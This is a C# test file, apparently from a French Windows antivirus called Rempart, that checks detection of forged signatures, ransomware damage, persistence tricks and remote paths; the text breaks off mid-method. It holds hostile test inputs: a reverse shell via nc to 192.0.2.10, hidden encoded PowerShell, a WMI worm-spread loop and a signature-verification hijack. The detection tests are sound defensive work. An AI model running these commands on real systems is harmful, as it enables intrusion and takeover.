using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Containers;
using Rempart.Core.Engine.Investigation;
using Rempart.Core.Models;
using Rempart.Core.Services;
using Rempart.Core.Util;
using Rempart.Service.Shields;

namespace Rempart.Service.Cli;

/// <summary>Auto-test des défauts corrigés lors de l'audit complet (cache, propagation, persistance, rançongiciel, réglages).</summary>
internal static class HardeningTests
{
    private static string S(params string[] parts) => string.Concat(parts);

    /// <summary>Fausses alertes du 18/12 : fichiers que Windows est en train d'installer ou de compiler lui-même.</summary>
    private static void WindowsFileTests(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        // Copie compilée par Windows d'une bibliothèque signée : seul ce que l'original ne contient pas est retenu.
        string windows = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
        string images = Path.Combine(windows, "assembly", "NativeImages_v4.0.30319_64");
        string? native = null;
        try
        {
            native = Directory.Exists(images)
                ? Directory.EnumerateDirectories(images, "System.Mana*").SelectMany(d => Directory.EnumerateFiles(d, "System.Management.Automation.ni.dll", SearchOption.AllDirectories)).FirstOrDefault()
                : null;
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
        {
            // dossier illisible : essai sauté
        }

        if (native is not null)
        {
            var scan = engine.ScanFile(native, options);
            truth($"Copie de PowerShell compilée par Windows ({scan.Score})", NativeImage.SignedSource(native, engine.Trust) is not null && scan.Verdict == Verdict.Clean, "original signé retrouvé, aucune alerte");
        }

        truth("Copie compilée : seulement dans le dossier de Windows", !NativeImage.IsPath(@"C:\Users\essai\AppData\Local\outil.ni.dll") &&
            NativeImage.SignedSource(Path.Combine(Environment.SystemDirectory, "kernel32.dll"), engine.Trust) is null, "ailleurs, rien n'est excusé");

        // Programme encore en cours d'écriture : la signature qu'il annonce n'est pas encore là.
        string folder = Path.Combine(Path.GetTempPath(), "rempart-essai-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(folder);
        try
        {
            byte[] Program(int length, uint offset, uint size, bool filled)
            {
                byte[] b = new byte[length];
                b[0] = (byte)'M';
                b[1] = (byte)'Z';
                b[0x3C] = 0x80;
                b[0x80] = (byte)'P';
                b[0x81] = (byte)'E';
                BitConverter.GetBytes((ushort)0x20B).CopyTo(b, 0x98);
                BitConverter.GetBytes(offset).CopyTo(b, 0x98 + 112 + 32);
                BitConverter.GetBytes(size).CopyTo(b, 0x98 + 112 + 36);
                if (filled)
                {
                    b[offset] = 0x40;
                }

                return b;
            }

            bool Waits(byte[] content)
            {
                string path = Path.Combine(folder, Guid.NewGuid().ToString("N") + ".exe");
                File.WriteAllBytes(path, content);
                return UnfinishedFile.AwaitsSignature(path);
            }

            truth("Programme encore en cours d'écriture", Waits(Program(8192, 16000, 4000, false)) && Waits(Program(8192, 4096, 2000, false)) &&
                !Waits(Program(8192, 4096, 2000, true)) && !Waits(Program(8192, 0, 0, false)), "signature annoncée mais absente : relu plus tard");

            string partial = Path.Combine(folder, "outil.exe");
            File.WriteAllBytes(partial, Program(8192, 16000, 4000, false));
            var now = DateTime.UtcNow;
            var threat = new ScanResult { Path = partial, Kind = FileKind.PE, Trust = TrustLevel.Unsigned, Verdict = Verdict.Malicious, Score = 95 };
            truth("Patience limitée", FileSystemShield.IsTooEarly(partial, threat, true, now, now) is not null && FileSystemShield.IsTooEarly(partial, threat, true, now.AddMinutes(-11), now) is null &&
                FileSystemShield.IsTooEarly(partial, threat, false, now.AddMinutes(-3), now) is null, "dix minutes au plus, et seulement tant que le fichier s'écrit");
        }
        finally
        {
            Directory.Delete(folder, recursive: true);
        }

        truth("Fichier installé par Windows", UnfinishedFile.IsInstalledByWindows(Path.Combine(Environment.SystemDirectory, "kernel32.dll")) &&
            !UnfinishedFile.IsInstalledByWindows(Path.Combine(Path.GetTempPath(), "kernel32.dll")), "reconnu à son propriétaire");

        // Script venu d'Internet : mis de côté pour ce qu'il contient, jamais pour sa seule provenance.
        ScanResult Script(int content) => new()
        {
            Verdict = Verdict.Suspicious, Score = content + 20,
            Findings = { new ThreatFinding("SCRIPT.ESSAI", "Rempart:Essai", ThreatCategory.Script, content, "essai"), new ThreatFinding("CTX.LOCATION", "Rempart:Essai", ThreatCategory.Heuristic, 10, "essai"), new ThreatFinding("CTX.MOTW", "Rempart:Essai", ThreatCategory.Heuristic, 10, "essai") }
        };
        truth("Script venu d'Internet mis de côté", FileSystemShield.DeservesIsolation(Script(55), "facture.js") && !FileSystemShield.DeservesIsolation(Script(45), "bibliotheque.min.js") &&
            !FileSystemShield.DeservesIsolation(Script(55), "notes.txt"), "pour son contenu ; une bibliothèque web téléchargée reste en place");

        // Signature fabriquée au nom de Microsoft ou d'un autre grand éditeur.
        truth("Signature fabriquée", TrustVerifier.IsForged(TrustVerifier.UntrustedRoot, "Microsoft Windows Production PCA 2011", 3) && TrustVerifier.IsForged(TrustVerifier.UntrustedRoot, "Google LLC", 1) &&
            !TrustVerifier.IsForged(TrustVerifier.UntrustedRoot, "Google LLC", 3) && !TrustVerifier.IsForged(0, "Microsoft Corporation", 3) &&
            TrustVerifier.IsForged(TrustVerifier.UntrustedRoot, "MICRO-STAR INTERNATIONAL CO., LTD.", 1) && !TrustVerifier.IsForged(TrustVerifier.UntrustedRoot, "Micro Studio", 1) &&
            TrustVerifier.IsForged(TrustVerifier.UntrustedRoot, "Lenovo (Beijing) Limited", 1) && !TrustVerifier.IsForged(TrustVerifier.UntrustedRoot, "LenovoLegionToolkit", 1) &&
            !TrustVerifier.IsForged(TrustVerifier.UntrustedRoot, "Essai SARL", 1), "grand nom sans autorité reconnue ; un petit éditeur non reconnu n'est pas accusé");

        // Labo du 23/12 : quatre virus portaient la vraie signature de Microsoft, recopiée d'un autre fichier.
        string twice = Path.Combine(Path.GetTempPath(), $"rempart-retrait-{Environment.ProcessId}.tmp");
        File.WriteAllText(twice, "essai");
        var gate = new RemovalGate();
        int removals = 0, answers = 0;
        Parallel.For(0, 6, _ =>
        {
            if (gate.Once(twice, () => { File.Delete(twice); Thread.Sleep(20); Interlocked.Increment(ref removals); })) { Interlocked.Increment(ref answers); }
        });
        File.WriteAllText(twice, "revenu");
        bool again = gate.Once(twice, () => File.Delete(twice));
        truth("Fichier jugé six fois en même temps, retiré une fois", removals == 1 && answers == 1 && again, "revenu ensuite au même endroit, il est retiré de nouveau");

        var arrived = new DateTime(2026, 12, 26, 13, 0, 0, DateTimeKind.Utc);
        truth("Certificat fait maison la veille", ScanEngine.IsFreshlyMade(arrived.AddDays(-3), arrived) && !ScanEngine.IsFreshlyMade(arrived.AddDays(-7), arrived) &&
            !ScanEngine.IsFreshlyMade(arrived.AddDays(-200), arrived), "un développeur honnête garde le sien des mois");
        const string Agent = "agent.exe install --silent --server https://poste.example.net --token 0123456789abcdef";
        truth("Outil de prise de contrôle inconnu, installé en silence", ToolAbuse.UnknownRemoteAgent(Agent) is { Score: 40 } &&
            ToolAbuse.UnknownRemoteAgent("agent.exe /install /quiet /url=poste.example.net:443 /enrollment-token=0123456789abcdef") is not null &&
            ToolAbuse.UnknownRemoteAgent(Agent.Replace("--silent ", "")) is null && ToolAbuse.UnknownRemoteAgent(Agent.Replace(" --token 0123456789abcdef", "")) is null &&
            ToolAbuse.UnknownRemoteAgent("setup.exe /S /D=C:\\Outil") is null && ToolAbuse.UnknownRemoteAgent(null) is null,
            "serveur, clé, silence et installation : il faut les quatre");

        truth("Signature volée à un grand éditeur", TrustVerifier.IsStolen(TrustVerifier.BadDigest, "Microsoft Corporation") && TrustVerifier.IsStolen(TrustVerifier.BadDigest, "Google LLC") &&
            !TrustVerifier.IsStolen(0, "Microsoft Corporation") && !TrustVerifier.IsStolen(TrustVerifier.BadDigest, "Essai SARL") && !TrustVerifier.IsStolen(TrustVerifier.BadDigest, null) &&
            !TrustVerifier.IsStolen(TrustVerifier.UntrustedRoot, "Microsoft Corporation"), "seulement si le contenu n'est pas celui qu'il a signé");
        var stolen = new CaseFile("mise-a-jour.exe", @"C:\Users\u\Downloads\mise-a-jour.exe", running: true).Add(Lens.Content, 45, "Signature volée ou cassée")
            .Add(Lens.Origin, 15, "venu d'Internet (marque du Web)").Add(Lens.Origin, 5, "rangé dans un dossier à risque (Téléchargements ou Temp)");
        truth("Signature volée, programme venu d'Internet", Detective.Judge(stolen, 80, 50).Ruling == Ruling.Pause && Detective.Judge(
            new CaseFile("jeu.exe", @"D:\Jeux\jeu.exe", running: true).Add(Lens.Content, 45, "Signature volée ou cassée"), 80, 50).Ruling < Ruling.Alert,
            "mis en pause au lancement ; le même fichier, modifié sur place par son utilisateur, reste tranquille");

        // Fausse bibliothèque : son nom (celui du fichier, ou celui qu'elle se donne) promet des centaines de fonctions.
        static PeInfo Library(string? name, int functions) => new() { IsDll = true, ExportName = name, ExportCount = functions };
        truth("Fausse bibliothèque connue", LibraryIdentity.Examine(Library("python314.dll", 3), "a1b2.exe") is not null && LibraryIdentity.Examine(Library(null, 0), "libcrypto-3-x64.dll") is not null &&
            LibraryIdentity.Examine(Library("jeu.dll", 2), @"C:\x\SQLite3.dll") is not null, "nom du fichier ou nom intérieur");
        truth("Vraies bibliothèques et noms ordinaires", LibraryIdentity.Examine(Library("python311.dll", 1629), "python311.dll") is null && LibraryIdentity.Examine(Library("python3.dll", 5), "python3.dll") is null &&
            LibraryIdentity.Examine(Library("version.dll", 14), "version.dll") is null && LibraryIdentity.Examine(Library("mon-outil.dll", 1), "mon-outil.dll") is null &&
            LibraryIdentity.Examine(new PeInfo { ExportName = "python314.dll" }, "python314.dll") is null, "une bibliothèque de Windows remplacée par un logiciel honnête n'est pas accusée");

        // Examen du 24/12 sur 1 000 programmes sains : la couche Unix de Cygwin (TestDisk, DFexplore, Git) était prise pour un injecteur.
        static List<ThreatFinding> Injector() => [new("INJECT.SECTION.API", "Essai", ThreatCategory.Injector, 40, ""), new("INJECT.REMOTE.API", "Essai", ThreatCategory.Injector, 25, ""),
            new("PE.HOLLOWING", "Essai", ThreatCategory.Injector, 21, ""), new("PE.WX", "Essai", ThreatCategory.Heuristic, 15, "")];
        int Left(PeInfo pe)
        {
            var list = Injector();
            LibraryIdentity.ExcuseUnixLayer(pe, list);
            return list.Sum(f => f.Score);
        }

        truth("Vraie couche Unix (Cygwin, MSYS2)", Left(Library("cygwin1.dll", 1748)) == 30 && Left(Library("msys-2.0.dll", 1767)) == 30, "créer des programmes à la manière d'Unix est son métier");
        truth("Injecteur qui prend son nom", Left(Library("cygwin1.dll", 12)) == 101 && Left(Library("autre.dll", 1748)) == 101 &&
            Left(new PeInfo { ExportName = "cygwin1.dll", ExportCount = 1748 }) == 101, "jugé comme un injecteur");

        // Compressé avec UPX : la table d'importations presque vide vient d'UPX, ce n'est pas un deuxième indice.
        var packed = new PeInfo { ImportCount = 4, EntryPointSection = 1 };
        packed.Sections.Add(new PeSection { Name = "UPX0", VirtualAddress = 0x1000, VirtualSize = 0x9000, Characteristics = 0xE0000080 });
        packed.Sections.Add(new PeSection { Name = "UPX1", VirtualAddress = 0xA000, VirtualSize = 0x5000, RawPointer = 0x400, RawSize = 0x5000, Characteristics = 0xE0000040, Entropy = 7.9 });
        packed.AllImports.UnionWith(["LoadLibraryA", "GetProcAddress", "VirtualProtect", "ExitProcess"]);
        var upx = PeAnalyzer.Analyze(packed, 2_000_000);
        packed.Sections[0].Name = packed.Sections[1].Name = ".abc";
        var unknown = PeAnalyzer.Analyze(packed, 2_000_000);
        truth($"UPX compté une seule fois ({upx.Sum(f => f.Score)} ; compresseur inconnu : {unknown.Sum(f => f.Score)})", upx.Any(f => f.RuleId == "PE.PACKER.UPX") &&
            upx.Sum(f => f.Score) < DecisionCenter.WitnessMinimum && unknown.Any(f => f.RuleId == "PE.IMPORTS.DYNAMIC") && unknown.Sum(f => f.Score) > upx.Sum(f => f.Score),
            "un compresseur inconnu garde tous ses indices");

        // VM du 27/12 : alerte « critique » à tort sur l'application « Obtenir de l'aide » de Microsoft.
        string apps = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), "WindowsApps");
        const string Library2 = "System.Management.Automation.dll";
        truth("PowerShell livré dans une application de Microsoft", ScanEngine.IsMicrosoftPowerShellLibrary($@"{apps}\Microsoft.GetHelp_10.2409.41132.0_x64__8wekyb3d8bbwe\{Library2}") &&
            !ScanEngine.IsMicrosoftPowerShellLibrary($@"{apps}\Essai.Outil_1.0.0.0_x64__abcdefghjkmnp\{Library2}") && !ScanEngine.IsMicrosoftPowerShellLibrary($@"C:\Users\u\__8wekyb3d8bbwe\{Library2}") &&
            !ScanEngine.IsMicrosoftPowerShellLibrary($@"{apps}\Essai.Outil_1.0.0.0_x64__abcdefghjkmnp\x__8wekyb3d8bbwe\{Library2}") &&
            !ScanEngine.IsMicrosoftPowerShellLibrary($@"{apps}\Microsoft.GetHelp_10.2409.41132.0_x64__8wekyb3d8bbwe\autre.dll"), "ce fichier-là, dans une application signée par Microsoft, et nulle part ailleurs");

        string real = Path.Combine(Environment.SystemDirectory, "version.dll");
        byte[] bytes = File.ReadAllBytes(real);
        using (var memory = new MemoryStream(bytes, writable: false))
        {
            var pe = PeAnalyzer.Parse(memory, headersOnly: true);
            truth("Fonctions offertes par une bibliothèque", pe is { IsDll: true, ExportCount: >= 10 and < 60 } && pe.ExportName?.Equals("version.dll", StringComparison.OrdinalIgnoreCase) == true,
                $"{pe?.ExportName} : {pe?.ExportCount} fonctions");
        }

        DisguisedTools(truth, engine, options);

        // En mémoire seulement : aucun faux fichier n'est posé sur le disque.
        truth("Fausse bibliothèque dans une archive", engine.ScanBuffer(bytes, "python314.dll", options).Findings.Any(f => f.RuleId == LibraryIdentity.RuleId) &&
            engine.ScanBuffer(bytes, "version.dll", options).Findings.All(f => f.RuleId != LibraryIdentity.RuleId), "jugée avec le nom qu'elle y porte");
        truth("Logiciel indésirable connu", UnwantedPublishers.Find("Global Microtrading PTE. LTD") == "MediaGet" && UnwantedPublishers.Find("Microsoft Corporation") is null && UnwantedPublishers.Find(null) is null,
            "dit une fois, jamais retiré d'office");

        // Modules de sécurité : un chemin avec des espaces reste entier.
        string client = @"C:\Program Files (x86)\Outil (1a2b)\Module.dll";
        truth("Modules LSA : chemin avec des espaces", PersistenceAnalyzer.PackageNames("msv1_0\0" + client).SequenceEqual(["msv1_0", client]) &&
            PersistenceAnalyzer.PackageNames("kerberos msv1_0, schannel").SequenceEqual(["kerberos", "msv1_0", "schannel"]), "lu en un seul morceau");
    }

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        WindowsFileTests(engine, options, truth);

        // Cache : un fichier modifié puis redaté doit être réanalysé.
        string file = Path.Combine(Path.GetTempPath(), "rempart-essai-" + Guid.NewGuid().ToString("N") + ".txt");
        try
        {
            File.WriteAllText(file, "contenu un");
            var date = new DateTime(2020, 1, 1, 0, 0, 0, DateTimeKind.Utc);
            File.SetLastWriteTimeUtc(file, date);
            bool first = FileStamp.TryGet(file, out var before);
            Thread.Sleep(20);
            File.WriteAllText(file, "contenu 2!");
            File.SetLastWriteTimeUtc(file, date);
            bool second = FileStamp.TryGet(file, out var after);
            truth("Cache : fichier remplacé, même taille et même date", first && second && before != after && before.Size == after.Size && before.LastWrite == after.LastWrite, "réanalysé");
        }
        finally
        {
            File.Delete(file);
        }

        // Propagation vers plusieurs machines : bloquée ; une copie simple vers un partage : notée.
        string spread = S("foreach ($m in $machines) { Copy-Item C:\\a.exe \"\\\\$m\\", "c$\\Windows\\Temp\\a.exe\"; Invoke-Wmi", "Method -ComputerName $m -Class Win32_", "Process -Name Create }");
        truth($"Ver : copie + lancement sur plusieurs machines ({ScriptTransfer.Analyze(spread)?.Score ?? 0})", ScriptTransfer.Analyze(spread) is { Score: >= 80 }, "bloqué");
        string single = S("Copy-Item C:\\a.txt \\\\SERVEUR\\", "c$\\Temp\\a.txt");
        truth($"Copie simple vers un partage ({ScriptTransfer.Analyze(single)?.Score ?? 0})", ScriptTransfer.Analyze(single) is { Score: < 50 }, "notée");

        // Commentaire magique : ne fait plus taire l'analyse.
        string magic = "Microsoft.PowerShell.Cmdlet" + "ization";
        truth("Script : un mot magique en commentaire ne suffit plus", !ScriptShield.IsGeneratedProxy($"# {magic}\nStart-" + "Process calc"), "analysé");

        // Chiffrement en place : en-tête disparu + contenu aléatoire.
        byte[] noise = new byte[4096];
        new Random(42).NextBytes(noise);
        byte[] png = noise.ToArray();
        new byte[] { 0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A }.CopyTo(png, 0);
        byte[] zip = noise.ToArray();
        new byte[] { 0x50, 0x4B, 0x03, 0x04 }.CopyTo(zip, 0);
        byte[] text = Encoding.UTF8.GetBytes(string.Concat(Enumerable.Repeat("Bonjour, voici une ligne de texte tout à fait ordinaire.\r\n", 40)));
        truth("Rançongiciel : photo détruite sur place", RansomwareShield.LooksDestroyed(".png", noise), "reconnue");
        truth("Rançongiciel : document détruit sur place", RansomwareShield.LooksDestroyed(".docx", noise), "reconnu");
        truth("Rançongiciel : texte détruit sur place", RansomwareShield.LooksDestroyed(".txt", noise), "reconnu");
        truth("Rançongiciel : vraie photo", !RansomwareShield.LooksDestroyed(".png", png), "intacte");
        truth("Rançongiciel : vrai document", !RansomwareShield.LooksDestroyed(".docx", zip), "intact");
        truth("Rançongiciel : vrai texte", !RansomwareShield.LooksDestroyed(".txt", text), "intact");
        truth("Rançongiciel : format inconnu", !RansomwareShield.LooksDestroyed(".xyz", noise), "jamais accusé");

        RenamedDocuments(truth);

        // Persistance : emplacements ajoutés.
        PersistenceVerdict Judge(PersistenceKind kind, string label, string name, string? data, string? old = null, string? expected = null, int score = 30) =>
            PersistenceAnalyzer.Evaluate(new PersistenceChange(kind, label, @"HKLM\SYSTEM\essai", name, data, old, expected, score), engine, options);

        truth("Service : chemin système normalisé", PersistenceAnalyzer.NormalizeServicePath(@"\SystemRoot\System32\drivers\x.sys")
            .EndsWith(@"\System32\drivers\x.sys", StringComparison.OrdinalIgnoreCase) && !PersistenceAnalyzer.NormalizeServicePath(@"\SystemRoot\System32\drivers\x.sys").StartsWith('\\'), "chemin complet");
        var svc = Judge(PersistenceKind.Service, "Service Windows", "Essai", Path.Combine(Environment.SystemDirectory, "svchost.exe") + " -k netsvcs", score: 10);
        truth($"Service ordinaire de Windows ({svc.Score})", svc.Score < options.SuspiciousThreshold, "aucune remarque");
        var shell = Judge(PersistenceKind.Service, "Service Windows", "Essai", S("cmd.exe /c power", "shell -w hidden -enc QQBBAEEA"), score: 30);
        truth($"Service qui lance un interpréteur caché ({shell.Score})", shell.Score >= options.SuspiciousThreshold, "suspect ou bloqué");
        var wmi = Judge(PersistenceKind.WmiConsumer, "Abonnement WMI", "Essai", S("power", "shell.exe -nop -w hidden -enc QQBBAEEA"), score: 50);
        truth($"Abonnement WMI avec commande cachée ({wmi.Score})", wmi.Score >= options.SuspiciousThreshold, "suspect ou bloqué");
        var packages = Judge(PersistenceKind.PackageList, "Modules de sécurité LSA", "Security Packages", "kerberos msv1_0 schannel wdigest tspkg pku2u", score: 60);
        truth($"Modules LSA de Windows ({packages.Score})", packages.Score < options.SuspiciousThreshold, "aucune remarque");

        // Persistance déguisée (vus sur de vrais virus au labo du 12/12) : nom d'un programme de Windows hors de sa place,
        // programme dans un dossier de Windows, extension trompeuse, tâche rangée parmi celles de Windows.
        string windows = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
        string x86 = Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86);
        truth("Déguisement : svchost.exe dans AppData", PersistenceAnalyzer.IsSystemNameMasquerade(@"C:\Users\essai\AppData\Local\Cache\svchost.exe"), "reconnu");
        truth("Déguisement : le vrai svchost.exe", !PersistenceAnalyzer.IsSystemNameMasquerade(Path.Combine(Environment.SystemDirectory, "svchost.exe")), "à sa place");
        truth("Déguisement : programme au nom ordinaire", !PersistenceAnalyzer.IsSystemNameMasquerade(@"C:\Users\essai\AppData\Local\Programs\Essai\essai.exe"), "non accusé");
        ScanResult Shell(string script, string name) => engine.ScanBuffer(Encoding.UTF8.GetBytes(script), name, options);
        truth("Shell inversé : écritures courantes", new[] { " 2>&1 | nc 192.0.2.10 4444", "\"", "'", ">& /dev/null", ";exit", "\n" }.All(end =>
            Shell(S("cat /tmp/f | /bi", "n/sh -i") + end, "essai.js").Findings.Any(f => f.RuleId == "BACKDOOR.REVSHELL.GENERIC")), "toujours reconnu");
        truth("Shell inversé : shell de connexion d'un éditeur de code", Shell(S("var j='exec /bi", "n/sh -ilc \"$1\" ;;';\n"), "moteur.cjs").Verdict == Verdict.Clean, "pas accusé");
        InstallerTests(truth);

        // Gardien de la mémoire (19/12) : les blocs de travail des gros fichiers sont rendus à Windows, sans interrompre l'analyse sans cesse.
        const long mb = 1 << 20;
        truth("Mémoire : rendue après de gros fichiers", MemoryTrim.ShouldTrim(2400 * mb, 250 * mb, TimeSpan.FromSeconds(30)) && MemoryTrim.ShouldTrim(500 * mb, 250 * mb, TimeSpan.FromMinutes(5)), "oui");
        truth("Mémoire : laissée tranquille en temps normal", !MemoryTrim.ShouldTrim(2400 * mb, 250 * mb, TimeSpan.FromSeconds(15)) && !MemoryTrim.ShouldTrim(500 * mb, 250 * mb, TimeSpan.FromMinutes(1)) &&
            !MemoryTrim.ShouldTrim(400 * mb, 250 * mb, TimeSpan.FromHours(1)) && !MemoryTrim.ShouldTrim(1300 * mb, 1250 * mb, TimeSpan.FromHours(1)), "jamais deux fois de suite, jamais pour une mémoire vraiment utile");

        truth("Mémoire : second rangement au calme", MemoryTrim.ShouldConfirm(640 * mb, 380 * mb, TimeSpan.FromMinutes(3), false) && !MemoryTrim.ShouldConfirm(640 * mb, 380 * mb, TimeSpan.FromMinutes(1), false) &&
            !MemoryTrim.ShouldConfirm(640 * mb, 380 * mb, TimeSpan.FromHours(1), true) && !MemoryTrim.ShouldConfirm(440 * mb, 380 * mb, TimeSpan.FromHours(1), false), "une seule fois, et seulement si la mémoire est restée haute");

        truth("Mémoire : rangée dès que les analyses s'arrêtent", MemoryTrim.ShouldTrimQuiet(200 * mb, 110 * mb, TimeSpan.FromMinutes(1), TimeSpan.FromSeconds(10)) &&
            !MemoryTrim.ShouldTrimQuiet(200 * mb, 110 * mb, TimeSpan.FromMinutes(1), TimeSpan.FromSeconds(2)) && !MemoryTrim.ShouldTrimQuiet(200 * mb, 110 * mb, TimeSpan.FromSeconds(20), TimeSpan.FromMinutes(5)) &&
            !MemoryTrim.ShouldTrimQuiet(150 * mb, 110 * mb, TimeSpan.FromHours(1), TimeSpan.FromHours(1)), "jamais pendant une analyse, jamais pour peu de chose");
        truth("Mémoire : réglage économe actif", GC.GetConfigurationVariables().TryGetValue("GCConserveMem", out object? economy) && Convert.ToInt64(economy) == 7, "System.GC.ConserveMemory");

        // Tampons d'analyse (23/12) : une réserve commune et plafonnée, au lieu d'un jeu complet par fil.
        ScanBuffers.ReleaseIdle(TimeSpan.Zero);
        byte[][] rented = Enumerable.Range(0, 6).Select(_ => ScanBuffers.Rent((9 << 20) + 1)).ToArray();
        bool distinct = rented.Distinct().Count() == 6 && rented.All(b => b.Length == 16 << 20);
        Array.ForEach(rented, ScanBuffers.Return);
        bool capped = ScanBuffers.Kept is > 0 and <= ScanBuffers.MaxKept;
        bool reused = rented.Contains(ScanBuffers.Rent(16 << 20));
        byte[] huge = ScanBuffers.Rent((40 << 20) + 5), small = ScanBuffers.Rent(1000);
        ScanBuffers.Return(huge);
        ScanBuffers.Return(small);
        bool exact = huge.Length == (40 << 20) + 5 && small.Length >= 1000;
        ScanBuffers.ReleaseIdle(TimeSpan.Zero);
        truth("Mémoire : tampons d'analyse partagés, plafonnés, puis rendus", distinct && capped && reused && exact && ScanBuffers.Kept == 0, $"{ScanBuffers.MaxKept / mb} Mo au plus");

        // Expression des règles oubliée puis préparée de nouveau : même réponse.
        var pattern = new Rempart.Core.Engine.Yara.YaraPattern("essai[0-9]{2,4}-(ab|cd)+", System.Text.RegularExpressions.RegexOptions.CultureInvariant);
        var firstUse = pattern.Get();
        string answer = firstUse.Match("xx essai123-abcd yy").Value;
        bool keptWhileUsed = Rempart.Core.Engine.Yara.YaraPattern.ReleaseIdle(TimeSpan.FromMinutes(5)) >= 0 && ReferenceEquals(pattern.Get(), firstUse);
        Thread.Sleep(20);
        bool forgotten = Rempart.Core.Engine.Yara.YaraPattern.ReleaseIdle(TimeSpan.Zero) > 0 && !pattern.Ready;
        truth("Mémoire : expression inutilisée oubliée, même réponse ensuite", answer == "essai123-abcd" && keptWhileUsed && forgotten && pattern.Get().Match("xx essai123-abcd yy").Value == answer &&
            firstUse.Match("xx essai123-abcd yy").Value == answer, answer);

        // Chemin vers un autre ordinateur (19/12) : jugé sur son adresse, jamais contacté. Demander si « \\serveur\x.exe » existe
        // suffit pour que Windows s'y connecte et lui présente l'identité de ce PC. (203.0.113.0/24 : adresses réservées aux essais.)
        truth("Autre ordinateur : adresses réseau reconnues", new[] { @"\\203.0.113.99\x\a.exe", "//serveur/x/a.exe", @"\\serveur@SSL\DavWWWRoot\a.exe", @"\\?\UNC\serveur\x\a.exe",
            @"\??\UNC\serveur\x\a.exe", @"\\.\UNC\serveur\x\a.exe", @"\\?\GLOBALROOT\Device\Mup\serveur\x\a.exe", "\"\\\\serveur\\x\\a.exe\"" }.All(LocalFile.IsRemote), "toutes");
        truth("Autre ordinateur : fichiers de ce PC", !new[] { @"C:\Windows\notepad.exe", @"\\?\C:\Windows\notepad.exe", @"\??\C:\Windows\notepad.exe", @"\SystemRoot\System32\x.sys", "notepad.exe", "/c", "",
            @"\\?\Volume{00000000-0000-0000-0000-000000000000}\x.exe", @"\\?\GLOBALROOT\Device\HarddiskVolume3\x.exe" }.Any(LocalFile.IsRemote) &&
            LocalFile.Exists(Path.Combine(Environment.SystemDirectory, "notepad.exe")), "aucun confondu");
        truth("Autre ordinateur : Internet ou réseau privé", LocalFile.InternetServer(@"\\203.0.113.99\x\a.exe") == "203.0.113.99" && LocalFile.InternetServer(@"\\?\UNC\203.0.113.99\x\a.exe") == "203.0.113.99" &&
            LocalFile.InternetServer(@"\\essai.invalid@SSL\DavWWWRoot\a.exe") == "essai.invalid" && LocalFile.InternetServer(@"\\192.168.1.20\x\a.exe") is null &&
            LocalFile.InternetServer(@"\\serveur\commun\a.exe") is null && LocalFile.InternetServer(@"C:\a.exe") is null, "le NAS de la maison n'est pas Internet");
        var abroad = Judge(PersistenceKind.CommandList, "Clé Run (utilisateur)", "Essai", @"\\203.0.113.99\x\a.exe", score: 0);
        truth($"Démarrage : programme rangé sur un serveur Internet ({abroad.Score})", abroad.Score >= options.SuspiciousThreshold, "suspect, sans contacter le serveur");
        var share = Judge(PersistenceKind.CommandList, "Clé Run (utilisateur)", "Essai", @"\\203-essai.invalid\commun\Mon Outil\outil.exe /reduit", score: 10);
        truth($"Démarrage : programme du serveur de l'entreprise ({share.Score})", share.Score < options.SuspiciousThreshold && share.Target == @"\\203-essai.invalid\commun\Mon Outil\outil.exe", "noté seulement, chemin lu en entier");
        var spy = Judge(PersistenceKind.PackageList, "Modules de sécurité LSA", "Security Packages", "kerberos\0" + @"\\203.0.113.99\x\m.dll", score: 60);
        truth($"Module de mots de passe sur un autre ordinateur ({spy.Score})", spy.Score >= options.MaliciousThreshold, "bloqué");
        SelfInstallTests(truth);
        DisguiseTests(engine, truth);

        // Vérification des signatures détournée (23/12) : sans cela, tout fichier paraît signé Microsoft, même aux yeux de Rempart.
        truth("Signatures : la pièce de Windows", Shields.PersistenceShield.SameModule("WINTRUST.DLL", "WINTRUST.DLL") && Shields.PersistenceShield.SameModule(@"%SystemRoot%\System32\MSISIP.DLL", "MSISIP.DLL") &&
            Shields.PersistenceShield.SameModule(Path.Combine(windows, "SysWOW64", "pwrshsip.dll"), "pwrshsip.dll"), "reconnue sous ses trois écritures");
        truth("Signatures : une bibliothèque du même nom rangée ailleurs", !Shields.PersistenceShield.SameModule(@"C:\ProgramData\Essai\WINTRUST.DLL", "WINTRUST.DLL") && !Shields.PersistenceShield.SameModule("ntdll.dll", "WINTRUST.DLL"), "refusée");
        var hijack = Judge(PersistenceKind.SensitiveValue, "Vérification des signatures de Windows", "FuncName", S("Dbg", "Ui", "Continue"), S("CryptSIP", "VerifyIndirectData"), S("CryptSIP", "VerifyIndirectData"), 95);
        truth($"Signatures : vérification remplacée par une fonction qui dit toujours oui ({hijack.Score})", hijack.Score >= options.MaliciousThreshold, "remise en place");
        var thief = Judge(PersistenceKind.LibraryEntry, "Module réseau à qui Windows confie le mot de passe à l'ouverture de session", "ProviderPath", typeof(HardeningTests).Assembly.Location, score: 75);
        truth($"Mot de passe d'ouverture de session confié à une bibliothèque non signée ({thief.Score})", thief.Score >= options.SuspiciousThreshold, "suspect ou bloqué");
        var official = Judge(PersistenceKind.LibraryEntry, "Module réseau à qui Windows confie le mot de passe à l'ouverture de session", "ProviderPath", @"%SystemRoot%\System32\ntlanman.dll", score: 75);
        truth($"Module réseau de Windows ({official.Score})", official.Score < options.SuspiciousThreshold, "aucune remarque");
        // Windows 10 range la bibliothèque de PowerShell à part (labo du 24/12 : prise pour un piratage, et le réglage de Windows réécrit).
        string trial = @"Software\Rempart-essai-" + Guid.NewGuid().ToString("N"), module = S("pwr", "shsip.dll"), verify = S("PsVer", "ifyHash");
        List<(PersistenceChange Change, bool Certain)> Read(string library, string function)
        {
            using (var key = Microsoft.Win32.Registry.CurrentUser.CreateSubKey(trial, writable: true, Microsoft.Win32.RegistryOptions.Volatile))
            {
                key.SetValue("Dll", library);
                key.SetValue("FuncName", function);
            }

            return Shields.PersistenceShield.SignatureEntries(Microsoft.Win32.Registry.CurrentUser, trial);
        }

